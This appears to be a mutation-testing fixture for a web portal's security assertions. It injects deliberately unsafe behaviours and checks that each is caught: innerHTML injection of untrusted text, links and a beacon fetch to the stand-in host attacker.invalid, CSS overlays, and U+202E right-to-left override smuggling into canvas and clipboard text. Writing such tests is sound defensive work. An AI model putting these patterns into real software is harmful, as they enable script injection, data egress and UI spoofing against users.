// Deliberately unsafe portal behaviours, injected before the portal runs. Each one must be caught by
// the assertion class it names in `expect`. They imitate the classic mistakes: HTML injection, active
// links, remote fetches, a script driven route change, lost escape tokens, a broken layout, markdown
// rendering, UI imitation, CSS injection, unbounded tooltips and raw canvas text.
const observe = body => `
(() => {
  const run = () => { if (!window.__m3hArm) return; ${body} };
  window.__m3hRun = run;
  const start = () => { new MutationObserver(run).observe(document.documentElement, { childList: true, subtree: true, characterData: true }); run(); };
  if (document.documentElement) start(); else document.addEventListener('DOMContentLoaded', start);
})();`

export const MUTATIONS = [
  ...Object.entries({ liveUpdate: '.ws-section tbody bdi', palette: '#palette-list .palette-title',
    reach: '#guided-collection-panel bdi', upload: '.upload-name', notes: '.note-text bdi', briefs: '.brief-inspector bdi' })
    .map(([name, selector]) => ({
      name: 'missing-marker-' + name, extended: true, expect: ['literal'], steps: [name],
      script: observe(`
        for (const el of document.querySelectorAll('${selector}')) {
          if (el.textContent.includes('FXH') && el.textContent.includes('U+202E'))
            el.textContent = el.textContent.replaceAll('U+202E', '');
        }`),
    })),
  // The events table already carries the full corpus. Injected overlays
  // deliberately obstruct clicks, so end this control at the table scan.
  { name: 'html-injection', expect: ['script', 'markup'], steps: ['events'], script: observe(`
    for (const e of document.querySelectorAll('bdi')) if (e.textContent.includes('FXH') && e.textContent.includes('<') && !e.dataset.m3hDone) { e.dataset.m3hDone = '1'; e.innerHTML = e.textContent; }`) },
  { name: 'active-links', expect: ['navigation'], steps: ['events'], script: observe(`
    for (const e of document.querySelectorAll('bdi')) if (e.textContent.includes('https://attacker.invalid') && !e.querySelector('a')) { const a = document.createElement('a'); a.href = 'https://attacker.invalid/x'; a.textContent = 'link'; e.append(a); }`) },
  { name: 'remote-fetch', expect: ['egress'], steps: ['events'], script: observe(`
    if (!window.__m3hFetched && document.body.textContent.includes('FXH')) { window.__m3hFetched = 1; fetch('https://attacker.invalid/beacon').catch(() => {}); }`) },
  { name: 'script-route-change', expect: ['navigation'], steps: ['events'], script: observe(`
    if (!window.__m3hMoved && document.body.textContent.includes('FXH')) { window.__m3hMoved = 1; history.pushState(null, '', '#/cases'); }`) },
  { name: 'lost-escape-tokens', expect: ['invisible'], steps: ['events', 'eventDetail'], script: observe(`
    for (const e of document.querySelectorAll('.esc')) e.replaceWith(String.fromCodePoint(parseInt(e.textContent.slice(2), 16)));`) },
  { name: 'layout-break', expect: ['layout'], steps: ['events'], script: observe(`
    if (document.querySelector('.analysis-results') && !document.getElementById('x-wide')) { const d = document.createElement('div'); d.id = 'x-wide'; d.style.cssText = 'position:absolute;left:0;top:0;width:4000px;height:1px'; document.body.append(d); }`) },
  { name: 'markdown-rendering', expect: ['literal'], steps: ['events'], script: observe(`
    for (const e of document.querySelectorAll('bdi')) if (e.textContent.includes('**bold**') && !e.querySelector('strong')) { const s = document.createElement('strong'); s.textContent = 'bold'; e.append(s); }`) },
  { name: 'ui-imitation', expect: ['imitation'], steps: ['events'], script: observe(`
    for (const e of document.querySelectorAll('bdi')) if (e.textContent.includes('Approved') && !e.querySelector('button')) { const b = document.createElement('button'); b.type = 'button'; b.append(...e.childNodes); e.append(b); }`) },
  { name: 'css-injection', expect: ['css'], steps: ['events'], script: observe(`
    if (document.body.textContent.includes('FXH') && !document.getElementById('x-cover')) { const d = document.createElement('div'); d.id = 'x-cover'; d.setAttribute('style', 'position:fixed;inset:0;background:#f00'); document.body.append(d); }`) },
  { name: 'unbounded-tooltips', expect: ['bounds'], steps: ['events'], script: observe(`
    for (const e of document.querySelectorAll('bdi[title]')) if (e.textContent.includes('FXHlong')) e.title = 'FXH' + 'T'.repeat(6000);`) },
  { name: 'raw-canvas-text', expect: ['canvas'], steps: ['graph'], script: `
    { const orig = CanvasRenderingContext2D.prototype.fillText; CanvasRenderingContext2D.prototype.fillText = function (t, ...r) { return orig.call(this, '\\u202e' + t, ...r); }; }` },
  { name: 'clipboard-raw', expect: ['clipboard'], steps: ['evidenceDetail'], script: `
    { const w = navigator.clipboard.writeText.bind(navigator.clipboard); window.addEventListener('click', () => { window.__m3hClip.push('x\\u202e'); }, true); }` },
]
